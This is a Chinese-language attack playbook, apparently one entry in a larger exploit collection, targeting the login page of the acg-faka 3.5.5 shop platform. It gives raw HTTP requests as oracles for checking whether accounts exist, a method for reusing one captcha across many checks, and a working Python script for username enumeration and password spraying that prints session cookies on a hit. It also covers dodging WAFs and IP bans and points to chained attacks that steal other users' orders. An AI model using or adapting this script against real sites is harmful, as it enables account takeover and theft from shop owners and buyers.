# acg-faka 3.5.5 登录面：不校验图形码 + 无限流 → 账号枚举 / 口令喷洒

## 0. 指纹与前置
- Cookie 名 `ACG-SHOP`；路由形如 `/user/api/<Controller>/<action>`（驼峰 action），查单页 `/user/index/query`。
- 3.5.5 源码 `app/Controller/User/Api/Authentication.php` 的 `login()`：**仅当站点设置 `login_verification == 1` 时才校验 captcha**。线上大量站点该开关为 0，因此：
  - `captcha=` 空串放行；
  - 甚至完全不传 `captcha` 参数也放行，直接进入账号查找分支。
- 无需 Cookie、无需会话、无需图形码。

## 1. 判据（两种 oracle）

### 1.1 登录接口（主通道）
```
POST /user/api/authentication/login HTTP/1.1
Host: TARGET
User-Agent: <浏览器 UA>
Referer: https://TARGET/user/authentication/login
Origin: https://TARGET
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

username=<候选账号/邮箱/手机号>&password=123456&captcha=&remember=0
```
| 响应 | 含义 |
|---|---|
| `{"code":0,"msg":"用户不存在"}` | 账号未注册 |
| `{"code":0,"msg":"密码错误"}` | 账号已注册（含被封禁账号也能枚举） |
| `{"code":200,"msg":"登录成功","data":[]}` | 口令正确，拿会话 |

### 1.2 EmailForgetCaptcha（备用通道）
```
GET  /user/captcha/image?action=emailForgetCaptcha     # 取 4 位图形码，ddddocr 识别
POST /user/api/authentication/EmailForgetCaptcha
Referer: https://TARGET/user/authentication/emailForget
Origin:  https://TARGET
Content-Type: application/x-www-form-urlencoded

email=<候选邮箱>&captcha=<4位码>
```
- `{"code":0,"msg":"该邮箱没有被注册"}` → 未注册
- `{"code":200,"msg":"验证码发送成功"}` → 已注册
- **阴性分支不销毁验证码**：同一个 4 位码可连续用于多次判定，只需 OCR 一次。

## 2. 限流判定
同一账号/同一 IP 连续 12 次、间隔 1s：全部 HTTP 200、文案无变化、无 `429`、无「请求过于频繁」、无失败锁定 → 判无应用层限流，可撒口令。
若出现 429/验证码强制，先降速到 2~5s/次并换出口 IP；仍被拦则本通道作废，改走同站 `index/query` 或注册/找回密码通道。

## 3. 脚本（python3 + requests，仅标准库 + requests）

```python
#!/usr/bin/env python3
# acg_faka_login_enum_spray.py  —  acg-faka 登录面无验证码枚举/喷洒
import sys, time, requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def post(base, path, data, cookie=None):
    url = base.rstrip('/') + path
    h = {"User-Agent": UA,
         "Content-Type": "application/x-www-form-urlencoded",
         "X-Requested-With": "XMLHttpRequest",
         "Referer": base.rstrip('/') + "/user/authentication/login",
         "Origin": base.rstrip('/')}
    if cookie:
        h["Cookie"] = cookie
    r = requests.post(url, data=data, headers=h, timeout=20, verify=False)
    try:
        return r, r.json()
    except Exception:
        return r, {"raw": r.text[:200]}

def probe(base, user, pwd="123456", cookie=None):
    r, j = post(base, "/user/api/authentication/login",
                {"username": user, "password": pwd, "captcha": "", "remember": "0"}, cookie)
    msg = str(j.get("msg", ""))
    if j.get("code") == 200 or "登录成功" in msg:
        return "HIT", msg, r
    if "不存在" in msg or "not exist" in msg.lower():
        return "NO", msg, r
    if "密码错误" in msg or "password" in msg.lower():
        return "EXISTS", msg, r
    return "UNKNOWN", msg, r

def main():
    mode = sys.argv[1]
    base = sys.argv[2]
    if mode == "enum":
        for line in open(sys.argv[3], encoding="utf-8"):
            u = line.strip()
            if not u:
                continue
            st, msg, _ = probe(base, u)
            print(f"{st:8} {u}  <- {msg}", flush=True)
            time.sleep(1.2)
    elif mode == "spray":
        users = [l.strip() for l in open(sys.argv[3], encoding="utf-8") if l.strip()]
        pwds = [l.strip() for l in open(sys.argv[4], encoding="utf-8") if l.strip()]
        for u in users:
            for p in pwds:
                st, msg, r = probe(base, u, p)
                print(f"{st:8} {u}:{p}  <- {msg}", flush=True)
                if st == "HIT":
                    print("COOKIE:", r.headers.get("Set-Cookie"))
                time.sleep(1.2)
    else:
        print("usage: enum <base> users.txt | spray <base> users.txt pwds.txt")

if __name__ == "__main__":
    requests.packages.urllib3.disable_warnings()
    main()
```

## 4. 失败时的常见原因
1. `login_verification=1`：响应恒为验证码错误，需先过图形码（`/user/captcha/image?action=loginCaptcha`）。
2. 前置 WAF/nginx 对 `/user/api/` 的 POST 返 403（约 548B nginx 默认页）：换 GET、改 action 首字母大写、或走 `POST /index.php?s=/user/api/authentication/login`（同库 id=1125 的双维度绕过）。
3. 站点为 acg-faka 3.6+/3.8+ 且开启了手机/邮箱二次校验：登录成功但会话权限受限，需再看 cookie 与 `/user/index` 是否可用。
4. 手机号字段：部分站点 username 只接受手机号或邮箱，用户名会一律回「用户不存在」——先用已知存在账号校准判据。
5. 大量请求后被封 IP（站点层封禁）：换出口、降速。

## 5. 后续链路
登录成功后即是普通买家会话，可访问 `/user/index/order` 等自有订单页；要跨用户取货仍走同站 `/user/api/index/query`（同库 id=1123）或 `index/secret` 免登录通道。本条只负责「账号是否存在 + 能否撞开口令」。